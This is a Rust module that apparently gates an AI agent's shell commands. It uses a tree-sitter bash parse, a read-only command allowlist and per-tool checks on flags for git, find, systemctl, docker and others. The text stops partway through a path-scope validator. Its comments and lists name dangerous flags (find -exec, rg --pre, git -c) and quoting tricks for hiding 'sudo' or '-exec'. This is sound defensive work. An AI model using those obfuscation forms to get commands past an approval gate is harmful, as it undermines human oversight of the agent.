pub mod approval;
pub mod sudo;

use serde::{Deserialize, Serialize};
use tree_sitter::{Node, Parser};

use crate::error::{AppError, AppResult};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum CommandClassification {
    SafeRead,
    RequiresApproval,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CommandAnalysis {
    pub classification: CommandClassification,
    pub reasons: Vec<String>,
    pub requires_sudo: bool,
    pub commands: Vec<String>,
}

impl CommandAnalysis {
    fn requires_approval(
        reason: impl Into<String>,
        requires_sudo: bool,
        commands: Vec<String>,
    ) -> Self {
        Self {
            classification: CommandClassification::RequiresApproval,
            reasons: vec![reason.into()],
            requires_sudo,
            commands,
        }
    }
}

/// Strictly read-only commands with no file-writing or arbitrary-execution flags.
const PURE_READ_ONLY_COMMANDS: &[&str] = &[
    "arch",
    "basename",
    "bzcat",
    "cal",
    "cat",
    "cksum",
    "cmp",
    "comm",
    "cut",
    "date",
    "df",
    "diff",
    "dig",
    "dir",
    "dirname",
    "du",
    "echo",
    "egrep",
    "env",
    "false",
    "fgrep",
    "file",
    "free",
    "grep",
    "groups",
    "head",
    "host",
    "hostname",
    "id",
    "jq",
    "last",
    "ls",
    "lsblk",
    "lscpu",
    "lsmem",
    "lspci",
    "lsusb",
    "md5sum",
    "netstat",
    "nl",
    "nproc",
    "nslookup",
    "pgrep",
    "printenv",
    "printf",
    "ps",
    "pwd",
    "readlink",
    "realpath",
    "rev",
    "sha1sum",
    "sha256sum",
    "sha512sum",
    "ss",
    "stat",
    "tac",
    "tail",
    "test",
    "tr",
    "traceroute",
    "tree",
    "true",
    "type",
    "uname",
    "uniq",
    "uptime",
    "w",
    "wc",
    "whereis",
    "which",
    "who",
    "whoami",
    "xzcat",
    "zcat",
    "zgrep",
    "[",
];

/// Analyze a bash command string using `tree-sitter-bash` and a strict read-only allowlist.
///
/// Any syntax error, unlisted command, write redirection, command substitution, process
/// substitution, variable assignment, control-flow block, or mutating subcommand/flag
/// fails closed to `CommandClassification::RequiresApproval`.
pub fn classify_command(command: &str) -> AppResult<CommandAnalysis> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Ok(CommandAnalysis::requires_approval(
            "Empty command requires approval",
            false,
            Vec::new(),
        ));
    }

    let mut parser = Parser::new();
    parser
        .set_language(&tree_sitter_bash::LANGUAGE.into())
        .map_err(|e| AppError::Internal(format!("Failed to initialize bash AST parser: {e}")))?;

    let tree = parser
        .parse(trimmed, None)
        .ok_or_else(|| AppError::Internal("Failed to parse command into bash AST".to_string()))?;

    let root = tree.root_node();
    let mut state = WalkState::default();

    if root.has_error() {
        collect_sudo_hints(root, trimmed.as_bytes(), &mut state);
        return Ok(CommandAnalysis::requires_approval(
            "Command contains shell syntax errors or unsupported constructs",
            state.requires_sudo,
            state.commands,
        ));
    }

    inspect_node(root, trimmed.as_bytes(), &mut state);

    let classification = if state.reasons.is_empty() && !state.commands.is_empty() {
        CommandClassification::SafeRead
    } else {
        if state.reasons.is_empty() {
            state
                .reasons
                .push("No allowlisted read-only command found".to_string());
        }
        CommandClassification::RequiresApproval
    };

    Ok(CommandAnalysis {
        classification,
        reasons: state.reasons,
        requires_sudo: state.requires_sudo,
        commands: state.commands,
    })
}

#[derive(Default)]
struct WalkState {
    reasons: Vec<String>,
    requires_sudo: bool,
    commands: Vec<String>,
}

impl WalkState {
    fn reject(&mut self, reason: impl Into<String>) {
        let msg = reason.into();
        if !self.reasons.contains(&msg) {
            self.reasons.push(msg);
        }
    }
}

fn node_text<'a>(node: Node<'_>, src: &'a [u8]) -> &'a str {
    node.utf8_text(src).unwrap_or("")
}

fn collect_sudo_hints(node: Node<'_>, src: &[u8], state: &mut WalkState) {
    if node.kind() == "command_name" {
        let name = extract_unquoted_text(node, src);
        let trimmed = name.trim();
        if !trimmed.is_empty() {
            if is_elevation_command(trimmed) {
                state.requires_sudo = true;
            }
            state.commands.push(trimmed.to_string());
        }
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        collect_sudo_hints(child, src, state);
    }
}

pub(crate) fn is_elevation_command(name: &str) -> bool {
    let base = command_basename(name);
    base == "sudo"
}

fn command_basename(raw: &str) -> &str {
    raw.rsplit('/').next().unwrap_or(raw)
}

fn inspect_node(node: Node<'_>, src: &[u8], state: &mut WalkState) {
    if node.is_error() || node.is_missing() {
        state.reject("Malformed shell syntax node");
        return;
    }

    match node.kind() {
        "program"
        | "list"
        | "pipeline"
        | "negated_command"
        | "subshell"
        | "redirected_statement" => {
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                if child.is_named() {
                    inspect_node(child, src, state);
                }
            }
        }
        "file_redirect" => {
            inspect_file_redirect(node, src, state);
        }
        "heredoc_redirect" | "herestring_redirect" => {
            state.reject(format!(
                "Redirection construct '{}' requires approval",
                node.kind()
            ));
        }
        "command" => {
            inspect_command(node, src, state);
        }
        "command_substitution" => {
            state.reject("Command substitution ($(...) or backticks) requires approval");
            collect_sudo_hints(node, src, state);
        }
        "process_substitution" => {
            state.reject("Process substitution (<(...) or >(...)) requires approval");
            collect_sudo_hints(node, src, state);
        }
        "comment" => {}
        other => {
            state.reject(format!("Shell construct '{other}' requires approval"));
            collect_sudo_hints(node, src, state);
        }
    }
}

fn inspect_file_redirect(node: Node<'_>, src: &[u8], state: &mut WalkState) {
    // Only allow benign stderr suppression/merging: `2>&1` or `2>/dev/null`.
    // Every other redirection (including `>`, `>>`, `&>`, `>|`, `<>`, `1>`, etc.) requires approval.
    let raw = node_text(node, src).trim();
    let normalized: String = raw.chars().filter(|c| !c.is_whitespace()).collect();
    if normalized == "2>&1" || normalized == "2>/dev/null" {
        return;
    }
    state.reject(format!("I/O redirection '{raw}' requires approval"));
}

fn inspect_command(node: Node<'_>, src: &[u8], state: &mut WalkState) {
    let mut cmd_name_node: Option<Node<'_>> = None;
    let mut args: Vec<String> = Vec::new();
    let mut cursor = node.walk();

    for child in node.children(&mut cursor) {
        if !child.is_named() {
            continue;
        }
        match child.kind() {
            "command_name" => {
                cmd_name_node = Some(child);
            }
            "variable_assignment" => {
                state.reject("Environment variable assignment prefix requires approval");
                if contains_substitution(child) {
                    state.reject("Command/process substitution in assignment requires approval");
                }
            }
            "file_redirect" => {
                inspect_file_redirect(child, src, state);
            }
            "heredoc_redirect" | "herestring_redirect" => {
                state.reject(format!(
                    "Redirection construct '{}' requires approval",
                    child.kind()
                ));
            }
            _ => {
                if contains_substitution(child) {
                    state.reject("Command/process substitution in arguments requires approval");
                    collect_sudo_hints(child, src, state);
                }
                args.push(extract_unquoted_text(child, src));
            }
        }
    }

    let Some(name_node) = cmd_name_node else {
        state.reject("Command without an explicit static command name requires approval");
        return;
    };

    if has_dynamic_name(name_node) {
        state.reject("Dynamic command name expansion requires approval");
        return;
    }

    let raw_name = extract_unquoted_text(name_node, src);
    if raw_name.is_empty() {
        state.reject("Empty command name requires approval");
        return;
    }

    state.commands.push(raw_name.clone());

    if is_elevation_command(&raw_name) {
        state.requires_sudo = true;
        state.reject(format!("Elevated command '{raw_name}' requires approval"));
        return;
    }

    let base = command_basename(&raw_name);
    if !is_allowlisted_command(base, &args, state) {
        state.reject(format!(
            "Command '{raw_name}' is not in the strict read-only allowlist"
        ));
    }
}

fn contains_substitution(node: Node<'_>) -> bool {
    if matches!(node.kind(), "command_substitution" | "process_substitution") {
        return true;
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        if contains_substitution(child) {
            return true;
        }
    }
    false
}

fn has_dynamic_name(node: Node<'_>) -> bool {
    if matches!(
        node.kind(),
        "expansion" | "simple_expansion" | "command_substitution" | "process_substitution"
    ) {
        return true;
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        if has_dynamic_name(child) {
            return true;
        }
    }
    false
}

/// Recursively resolve an AST argument/name node into its effective unquoted/unescaped string,
/// defeating partial-quote concatenation (`"-e"xec`), backslash escaping (`\sudo`, `\-exec`),
/// and ANSI-C quoting (`$'sudo'`, `$'\x73udo'`, `$'-e\x78ec'`).
pub(crate) fn extract_unquoted_text(node: Node<'_>, src: &[u8]) -> String {
    match node.kind() {
        "concatenation" | "command_name" => {
            let mut out = String::new();
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                out.push_str(&extract_unquoted_text(child, src));
            }
            out
        }
        "raw_string" => {
            let text = node_text(node, src);
            text.strip_prefix('\'')
                .and_then(|s| s.strip_suffix('\''))
                .unwrap_or(text)
                .to_string()
        }
        "string" => {
            let text = node_text(node, src);
            let inner = text
                .strip_prefix('"')
                .and_then(|s| s.strip_suffix('"'))
                .unwrap_or(text);
            unescape_double_quoted(inner)
        }
        "translated_string" => {
            let text = node_text(node, src);
            let inner = text
                .strip_prefix("$\"")
                .and_then(|s| s.strip_suffix('"'))
                .unwrap_or(text);
            unescape_double_quoted(inner)
        }
        "ansi_c_string" => {
            let text = node_text(node, src);
            let inner = text
                .strip_prefix("$'")
                .and_then(|s| s.strip_suffix('\''))
                .unwrap_or(text);
            unescape_ansi_c(inner)
        }
        _ => unescape_unquoted_word(node_text(node, src).trim()),
    }
}

fn unescape_unquoted_word(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars();
    while let Some(ch) = chars.next() {
        if ch == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(next) => out.push(next),
                None => out.push('\\'),
            }
        } else {
            out.push(ch);
        }
    }
    out
}

fn unescape_double_quoted(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars();
    while let Some(ch) = chars.next() {
        if ch == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(next @ ('$' | '`' | '"' | '\\')) => out.push(next),
                Some(other) => {
                    out.push('\\');
                    out.push(other);
                }
                None => out.push('\\'),
            }
        } else {
            out.push(ch);
        }
    }
    out
}

fn unescape_ansi_c(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch != '\\' {
            out.push(ch);
            continue;
        }
        match chars.next() {
            Some('a') => out.push('\x07'),
            Some('b') => out.push('\x08'),
            Some('e' | 'E') => out.push('\x1b'),
            Some('f') => out.push('\x0c'),
            Some('n') => out.push('\n'),
            Some('r') => out.push('\r'),
            Some('t') => out.push('\t'),
            Some('v') => out.push('\x0b'),
            Some('\\') => out.push('\\'),
            Some('\'') => out.push('\''),
            Some('"') => out.push('"'),
            Some('?') => out.push('?'),
            Some('x') => {
                let mut hex = String::new();
                for _ in 0..2 {
                    if let Some(&c) = chars.peek() {
                        if c.is_ascii_hexdigit() {
                            hex.push(c);
                            chars.next();
                        } else {
                            break;
                        }
                    }
                }
                if let Ok(val) = u8::from_str_radix(&hex, 16) {
                    out.push(char::from(val));
                } else {
                    out.push_str("\\x");
                    out.push_str(&hex);
                }
            }
            Some(u @ ('u' | 'U')) => {
                let max_digits = if u == 'u' { 4 } else { 8 };
                let mut hex = String::new();
                for _ in 0..max_digits {
                    if let Some(&c) = chars.peek() {
                        if c.is_ascii_hexdigit() {
                            hex.push(c);
                            chars.next();
                        } else {
                            break;
                        }
                    }
                }
                if let Some(decoded) = u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32) {
                    out.push(decoded);
                } else {
                    out.push('\\');
                    out.push(u);
                    out.push_str(&hex);
                }
            }
            Some('c') => {
                if let Some(ctrl) = chars.next() {
                    let byte = (ctrl as u8) & 0x1f;
                    out.push(char::from(byte));
                } else {
                    out.push_str("\\c");
                }
            }
            Some(first @ '0'..='7') => {
                let mut oct = String::new();
                oct.push(first);
                for _ in 0..2 {
                    if let Some(&c) = chars.peek() {
                        if matches!(c, '0'..='7') {
                            oct.push(c);
                            chars.next();
                        } else {
                            break;
                        }
                    }
                }
                if let Ok(val) = u32::from_str_radix(&oct, 8) {
                    out.push(char::from((val & 0xff) as u8));
                }
            }
            Some(other) => {
                out.push('\\');
                out.push(other);
            }
            None => out.push('\\'),
        }
    }
    out
}

fn is_allowlisted_command(base: &str, args: &[String], state: &mut WalkState) -> bool {
    if PURE_READ_ONLY_COMMANDS.contains(&base) {
        // Guard `env` against executing arbitrary commands (only allow 0 args to print env)
        if base == "env" && !args.is_empty() {
            state.reject("Running 'env' with arguments requires approval");
            return false;
        }
        return true;
    }

    match base {
        "rg" => {
            if args.iter().any(|a| {
                a == "--pre"
                    || a.starts_with("--pre=")
                    || a == "--pre-glob"
                    || a.starts_with("--pre-glob=")
            }) {
                state.reject("'rg' with --pre preprocessor execution requires approval");
                return false;
            }
            true
        }
        "sort" => {
            if args.iter().any(|a| {
                a == "--output"
                    || a.starts_with("--output=")
                    || (a.starts_with('-') && !a.starts_with("--") && a.contains('o'))
            }) {
                state.reject("'sort' with output file flag (-o/--output) requires approval");
                return false;
            }
            true
        }
        "find" => {
            const DANGEROUS_FIND_FLAGS: &[&str] = &[
                "-exec", "-execdir", "-ok", "-okdir", "-delete", "-fls", "-fprint", "-fprint0",
                "-fprintf",
            ];
            if args
                .iter()
                .any(|a| DANGEROUS_FIND_FLAGS.contains(&a.as_str()))
            {
                state.reject("'find' with mutating or exec action requires approval");
                return false;
            }
            true
        }
        "mount" => {
            if args.is_empty() || args == ["-l"] {
                true
            } else {
                state.reject("'mount' with arguments requires approval");
                false
            }
        }
        "ping" => {
            // Allow bounded ping only (`-c <count>`) so it never hangs forever
            if args.iter().any(|a| a == "-c" || a.starts_with("-c")) {
                true
            } else {
                state.reject("'ping' without '-c' count limit requires approval");
                false
            }
        }
        "dmesg" => is_safe_dmesg_command(args, state),
        "git" => is_safe_git_command(args, state),
        "systemctl" => is_safe_systemctl_command(args, state),
        "journalctl" => is_safe_journalctl_command(args, state),
        "docker" | "podman" => is_safe_container_command(base, args, state),
        "kubectl" => is_safe_kubectl_command(args, state),
        "ip" => is_safe_ip_command(args, state),
        "pacman" => is_safe_pacman_command(args, state),
        "dpkg" => is_safe_dpkg_command(args, state),
        "tar" => is_safe_tar_command(args, state),
        _ => false,
    }
}

fn is_safe_git_command(args: &[String], state: &mut WalkState) -> bool {
    // Reject `-c` / `--config-env` / `--exec-path` / `--output` which can execute or write files
    if args.iter().any(|a| {
        a == "-c"
            || a.starts_with("-c")
            || a == "--config-env"
            || a.starts_with("--config-env=")
            || a == "--exec-path"
            || a.starts_with("--exec-path=")
            || a == "--output"
            || a.starts_with("--output=")
    }) {
        state.reject("'git' with config, exec, or output file flags requires approval");
        return false;
    }

    let mut iter = args.iter().peekable();
    // Skip safe global repo path flag `-C <dir>` or `--no-pager`
    while let Some(arg) = iter.peek() {
        if *arg == "-C" {
            iter.next();
            iter.next();
        } else if *arg == "--no-pager" || arg.starts_with("-C") {
            iter.next();
        } else {
            break;
        }
    }

    let Some(subcmd) = iter.next().map(String::as_str) else {
        return false;
    };

    let rest: Vec<&str> = iter.map(String::as_str).collect();
    match subcmd {
        "status" | "log" | "diff" | "show" | "rev-parse" | "describe" | "ls-files" | "blame"
        | "shortlog" => true,
        "branch" => is_safe_git_branch_args(&rest, state),
        "tag" => {
            if rest.is_empty() || rest.iter().all(|a| *a == "-l" || *a == "--list") {
                true
            } else {
                state.reject("'git tag' with non-listing arguments requires approval");
                false
            }
        }
        _ => {
            state.reject(format!("'git {subcmd}' is not a read-only git subcommand"));
            false
        }
    }
}

fn is_safe_git_branch_args(rest: &[&str], state: &mut WalkState) -> bool {
    const SAFE_BOOL_FLAGS: &[&str] = &[
        "-a",
        "--all",
        "-r",
        "--remotes",
        "-l",
        "--list",
        "-v",
        "-vv",
        "--verbose",
        "--show-current",
        "--merged",
        "--no-merged",
        "--color",
        "--no-color",
        "--no-column",
        "-q",
        "--quiet",
    ];
    const SAFE_VALUE_FLAGS: &[&str] = &[
        "--sort",
        "--format",
        "--contains",
        "--no-contains",
        "--points-at",
    ];
    const SAFE_PREFIX_FLAGS: &[&str] = &[
        "--sort=",
        "--format=",
        "--color=",
        "--contains=",
        "--no-contains=",
        "--merged=",
        "--no-merged=",
        "--points-at=",
    ];

    let mut iter = rest.iter().copied();
    while let Some(arg) = iter.next() {
        if SAFE_BOOL_FLAGS.contains(&arg)
            || SAFE_PREFIX_FLAGS
                .iter()
                .any(|prefix| arg.starts_with(prefix))
        {
            continue;
        }
        if SAFE_VALUE_FLAGS.contains(&arg) {
            if iter.next().is_none() {
                state.reject(format!("'git branch' flag '{arg}' requires a value"));
                return false;
            }
            continue;
        }
        state.reject(format!(
            "'git branch' argument '{arg}' is not in the strict read-only allowlist"
        ));
        return false;
    }
    true
}

fn is_safe_dmesg_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_LONG_BOOL_FLAGS: &[&str] = &[
        "--ctime",
        "--human",
        "--decode",
        "--kernel",
        "--userspace",
        "--raw",
        "--show-delta",
        "--reltime",
        "--notime",
        "--nopager",
        "--noescape",
        "--json",
    ];
    const SAFE_LONG_VALUE_FLAGS: &[&str] = &[
        "--level",
        "--facility",
        "--time-format",
        "--color",
        "--since",
        "--until",
    ];

    let mut iter = args.iter();
    while let Some(arg) = iter.next() {
        if arg.starts_with("--") {
            if let Some((flag, _val)) = arg.split_once('=') {
                if !SAFE_LONG_VALUE_FLAGS.contains(&flag) {
                    state.reject(format!(
                        "'dmesg' flag '{arg}' is not in the strict read-only allowlist"
                    ));
                    return false;
                }
            } else if SAFE_LONG_BOOL_FLAGS.contains(&arg.as_str()) {
                continue;
            } else if SAFE_LONG_VALUE_FLAGS.contains(&arg.as_str()) {
                if iter.next().is_none() {
                    state.reject(format!("'dmesg' flag '{arg}' requires a value"));
                    return false;
                }
            } else {
                state.reject(format!(
                    "'dmesg' flag '{arg}' is not in the strict read-only allowlist"
                ));
                return false;
            }
        } else if arg.starts_with('-') && arg.len() > 1 {
            let short = &arg[1..];
            if short == "l" || short == "f" {
                if iter.next().is_none() {
                    state.reject(format!("'dmesg' flag '{arg}' requires a value"));
                    return false;
                }
            } else if short.chars().all(|ch| {
                matches!(
                    ch,
                    'T' | 'H' | 'x' | 'k' | 'u' | 'r' | 'd' | 'e' | 't' | 'P' | 'L' | 'S'
                )
            }) {
                continue;
            } else {
                state.reject(format!(
                    "'dmesg' flag '{arg}' is not in the strict read-only allowlist"
                ));
                return false;
            }
        } else {
            state.reject(format!(
                "'dmesg' argument '{arg}' is not in the strict read-only allowlist"
            ));
            return false;
        }
    }
    true
}

fn is_safe_systemctl_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_GLOBAL_BOOL_FLAGS: &[&str] = &[
        "--user",
        "--system",
        "--no-pager",
        "--no-legend",
        "--plain",
        "--full",
        "-l",
        "--all",
        "-a",
        "--quiet",
        "-q",
        "--failed",
        "--no-ask-password",
    ];
    const SAFE_GLOBAL_VALUE_FLAGS: &[&str] = &[
        "-t",
        "--type",
        "--state",
        "-p",
        "--property",
        "-n",
        "--lines",
        "-o",
        "--output",
    ];

    let mut iter = args.iter();
    let mut subcmd: Option<&str> = None;

    while let Some(arg) = iter.next() {
        if !arg.starts_with('-') {
            subcmd = Some(arg.as_str());
            break;
        }
        if let Some((flag, _val)) = arg.split_once('=') {
            if !SAFE_GLOBAL_VALUE_FLAGS.contains(&flag) {
                state.reject(format!(
                    "'systemctl' leading flag '{arg}' is not in the read-only allowlist"
                ));
                return false;
            }
        } else if SAFE_GLOBAL_BOOL_FLAGS.contains(&arg.as_str()) {
            continue;
        } else if SAFE_GLOBAL_VALUE_FLAGS.contains(&arg.as_str()) {
            if iter.next().is_none() {
                state.reject(format!("'systemctl' flag '{arg}' requires a value"));
                return false;
            }
        } else {
            state.reject(format!(
                "'systemctl' leading flag '{arg}' is not in the read-only allowlist"
            ));
            return false;
        }
    }

    match subcmd {
        Some(
            "status" | "is-active" | "is-enabled" | "is-failed" | "list-units" | "list-unit-files"
            | "list-timers" | "list-sockets" | "show" | "cat",
        ) => true,
        Some(other) => {
            state.reject(format!("'systemctl {other}' is not a read-only subcommand"));
            false
        }
        None => false,
    }
}

fn is_safe_journalctl_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_BOOL_FLAGS: &[&str] = &[
        "-k",
        "--dmesg",
        "-e",
        "--pager-end",
        "-r",
        "--reverse",
        "-x",
        "--catalog",
        "-a",
        "--all",
        "-q",
        "--quiet",
        "-m",
        "--merge",
        "-l",
        "--full",
        "--no-pager",
        "--no-full",
        "--no-hostname",
        "--utc",
        "--system",
        "--user",
        "--list-boots",
        "--disk-usage",
        "--fields",
        "--show-cursor",
        "--no-tail",
    ];
    const SAFE_VALUE_FLAGS: &[&str] = &[
        "-u",
        "--unit",
        "--user-unit",
        "-n",
        "--lines",
        "-p",
        "--priority",
        "-S",
        "--since",
        "-U",
        "--until",
        "-o",
        "--output",
        "-t",
        "--identifier",
        "-g",
        "--grep",
        "--facility",
    ];

    let mut iter = args.iter().peekable();
    while let Some(arg) = iter.next() {
        if arg == "-b" || arg == "--boot" {
            // `-b` / `--boot` optionally accepts a boot offset/ID (e.g. `0`, `-1`, or hex ID)
            if let Some(next) = iter.peek() {
                let is_boot_offset = next.starts_with('-')
                    && next.len() > 1
                    && next[1..].chars().all(|c| c.is_ascii_digit());
                if is_boot_offset || !next.starts_with('-') {
                    iter.next();
                }
            }
            continue;
        }
        if arg.starts_with("--boot=") || arg.starts_with("--case-sensitive=") {
            continue;
        }
        if SAFE_BOOL_FLAGS.contains(&arg.as_str()) {
            continue;
        }
        if let Some((flag, _val)) = arg.split_once('=') {
            if SAFE_VALUE_FLAGS.contains(&flag) {
                continue;
            }
            // Allow journal field matches like `_SYSTEMD_UNIT=sshd.service` or `PRIORITY=3`
            let valid_field_match = !flag.is_empty()
                && !flag.starts_with('-')
                && flag
                    .chars()
                    .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_');
            if valid_field_match {
                continue;
            }
            state.reject(format!(
                "'journalctl' argument '{arg}' is not in the strict read-only allowlist"
            ));
            return false;
        }
        if SAFE_VALUE_FLAGS.contains(&arg.as_str()) {
            if iter.next().is_none() {
                state.reject(format!("'journalctl' flag '{arg}' requires a value"));
                return false;
            }
            continue;
        }
        // Allow compact short flags like `-xe`, `-n50`, `-b0`, `-b-1`
        if arg.starts_with('-') && !arg.starts_with("--") && arg.len() > 1 {
            let short = &arg[1..];
            if let Some(rest) = short.strip_prefix('n') {
                if !rest.is_empty() && rest.chars().all(|c| c.is_ascii_digit()) {
                    continue;
                }
            }
            if short
                .chars()
                .all(|ch| matches!(ch, 'k' | 'e' | 'r' | 'x' | 'a' | 'q' | 'm' | 'l' | 'b'))
            {
                continue;
            }
        }
        state.reject(format!(
            "'journalctl' argument '{arg}' is not in the strict read-only allowlist"
        ));
        return false;
    }
    true
}

fn is_safe_container_command(tool: &str, args: &[String], state: &mut WalkState) -> bool {
    let mut iter = args.iter();
    let Some(first) = iter.next().map(String::as_str) else {
        return false;
    };

    if first.starts_with('-') {
        state.reject(format!(
            "'{tool}' leading flag '{first}' before subcommand requires approval"
        ));
        return false;
    }

    match first {
        "ps" | "images" | "logs" | "inspect" | "version" | "info" | "top" | "port" => true,
        "stats" => {
            if iter.any(|a| a == "--no-stream") {
                true
            } else {
                state.reject(format!(
                    "'{tool} stats' requires '--no-stream' to avoid hanging"
                ));
                false
            }
        }
        "network" | "volume" => match iter.next().map(String::as_str) {
            Some("ls" | "inspect") => true,
            Some(other) => {
                state.reject(format!(
                    "'{tool} {first} {other}' is not a read-only subcommand"
                ));
                false
            }
            None => false,
        },
        other => {
            state.reject(format!("'{tool} {other}' is not a read-only subcommand"));
            false
        }
    }
}

fn is_safe_kubectl_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_GLOBAL_BOOL_FLAGS: &[&str] = &["-A", "--all-namespaces", "--no-headers"];
    const SAFE_GLOBAL_VALUE_FLAGS: &[&str] = &["-n", "--namespace", "--context"];

    let mut iter = args.iter();
    let mut subcmd: Option<&str> = None;

    while let Some(arg) = iter.next() {
        if !arg.starts_with('-') {
            subcmd = Some(arg.as_str());
            break;
        }
        if let Some((flag, _val)) = arg.split_once('=') {
            if !SAFE_GLOBAL_VALUE_FLAGS.contains(&flag) {
                state.reject(format!(
                    "'kubectl' leading flag '{arg}' is not in the read-only allowlist"
                ));
                return false;
            }
        } else if SAFE_GLOBAL_BOOL_FLAGS.contains(&arg.as_str()) {
            continue;
        } else if SAFE_GLOBAL_VALUE_FLAGS.contains(&arg.as_str()) {
            if iter.next().is_none() {
                state.reject(format!("'kubectl' flag '{arg}' requires a value"));
                return false;
            }
        } else {
            state.reject(format!(
                "'kubectl' leading flag '{arg}' is not in the read-only allowlist"
            ));
            return false;
        }
    }

    match subcmd {
        Some(
            "get" | "describe" | "logs" | "top" | "version" | "cluster-info" | "explain"
            | "api-resources",
        ) => true,
        Some(other) => {
            state.reject(format!("'kubectl {other}' is not a read-only subcommand"));
            false
        }
        None => false,
    }
}

fn is_safe_ip_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_LEADING_FLAGS: &[&str] = &[
        "-4",
        "-6",
        "-o",
        "-oneline",
        "--oneline",
        "-br",
        "-brief",
        "--brief",
        "-c",
        "-color",
        "-s",
        "-stats",
        "-statistics",
        "-d",
        "-details",
        "-j",
        "-json",
        "-p",
        "-pretty",
        "-h",
        "-human",
        "-human-readable",
        "-r",
        "-resolve",
        "-V",
        "-Version",
    ];

    let mut iter = args.iter();
    let mut object: Option<&str> = None;

    for arg in iter.by_ref() {
        if !arg.starts_with('-') {
            object = Some(arg.as_str());
            break;
        }
        let flag_name = arg.split('=').next().unwrap_or(arg.as_str());
        if !SAFE_LEADING_FLAGS.contains(&flag_name) {
            state.reject(format!(
                "'ip' leading flag '{arg}' is not in the read-only allowlist"
            ));
            return false;
        }
    }

    let object_ok = matches!(
        object,
        Some("addr" | "address" | "a" | "route" | "r" | "link" | "l" | "neigh" | "n")
    );
    if !object_ok {
        state.reject("'ip' subcommand is not in the read-only allowlist");
        return false;
    }

    let action = iter.next().map(String::as_str);
    let action_ok = matches!(action, None | Some("show" | "list" | "ls" | "get"));
    if !action_ok {
        state.reject("'ip' mutating action requires approval");
        return false;
    }
    true
}

fn is_safe_pacman_command(args: &[String], state: &mut WalkState) -> bool {
    let Some(first) = args.first().map(String::as_str) else {
        return false;
    };
    if first.starts_with("-Q") || first == "-Si" || first == "-Ss" {
        return true;
    }
    state.reject(format!("'pacman {first}' requires approval"));
    false
}

fn is_safe_dpkg_command(args: &[String], state: &mut WalkState) -> bool {
    let Some(first) = args.first().map(String::as_str) else {
        return false;
    };
    if matches!(
        first,
        "-l" | "-s" | "-L" | "-S" | "--list" | "--status" | "--listfiles" | "--search"
    ) {
        return true;
    }
    state.reject(format!("'dpkg {first}' requires approval"));
    false
}

fn is_safe_tar_command(args: &[String], state: &mut WalkState) -> bool {
    const SAFE_TAR_LONG_FLAGS: &[&str] = &[
        "--list",
        "--verbose",
        "--file",
        "--gzip",
        "--gunzip",
        "--bzip2",
        "--xz",
        "--zstd",
        "--auto-compress",
    ];
    let mut has_list = false;
    for arg in args {
        if arg.starts_with("--") {
            let flag_name = arg.split('=').next().unwrap_or(arg.as_str());
            if !SAFE_TAR_LONG_FLAGS.contains(&flag_name) {
                state.reject(format!(
                    "'tar' flag '{arg}' is not in the read-only allowlist"
                ));
                return false;
            }
            if flag_name == "--list" {
                has_list = true;
            }
        } else if arg.starts_with('-') && arg.len() > 1 {
            for ch in arg.chars().skip(1) {
                if ch == 't' {
                    has_list = true;
                } else if !matches!(ch, 'v' | 'f' | 'z' | 'j' | 'J' | 'a') {
                    state.reject(format!(
                        "'tar' short flag '-{ch}' is not in the read-only allowlist"
                    ));
                    return false;
                }
            }
        }
    }
    if !has_list {
        state.reject("'tar' is only allowlisted for listing (-t/--list)");
        return false;
    }
    true
}

/// Lexically normalizes a POSIX path (resolving `.` and `..` segments).
pub fn normalize_posix_path(path: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for segment in path.split('/') {
        match segment {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            other => parts.push(other),
        }
    }
    if parts.is_empty() {
        "/".to_string()
    } else {
        format!("/{}", parts.join("/"))
    }
}

/// Resolves `candidate` against `base_dir` and normalizes lexically.
pub fn resolve_posix_path(base_dir: &str, candidate: &str) -> String {
    let trimmed = candidate.trim();
    if trimmed.starts_with('/') {
        normalize_posix_path(trimmed)
    } else {
        normalize_posix_path(&format!("{}/{}", base_dir.trim_end_matches('/'), trimmed))
    }
}

/// Returns true iff `path` equals `allowed_root` or is a descendant of `allowed_root`.
pub fn is_path_within_root(path: &str, allowed_root: &str) -> bool {
    let norm_path = normalize_posix_path(path);
    let norm_root = normalize_posix_path(allowed_root);
    if norm_root == "/" {
        return true;
    }
    norm_path == norm_root || norm_path.starts_with(&format!("{norm_root}/"))
}

/// Uses `tree-sitter-bash` to verify that a shell command does not reference paths
/// outside `allowed_root` (via absolute paths, `..` traversal, `~` home expansion,
/// dynamic variable/command expansions, unescaped/ANSI-C quoting, attached flags, or
/// cumulative `cd` / `pushd` / `popd` sequences). Fails closed on syntax errors.
pub fn validate_command_within_root(
    command: &str,
    effective_cwd: &str,
    allowed_root: &str,
) -> AppResult<()> {
    let norm_root = normalize_posix_path(allowed_root);
    let norm_cwd = normalize_posix_path(effective_cwd);
    if !is_path_within_root(&norm_cwd, &norm_root) {
        return Err(AppError::Validation(format!(
            "Working directory '{norm_cwd}' is outside the allowed AI folder scope '{norm_root}'"
        )));
    }

    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Ok(());
    }

    let mut parser = Parser::new();
    parser
        .set_language(&tree_sitter_bash::LANGUAGE.into())
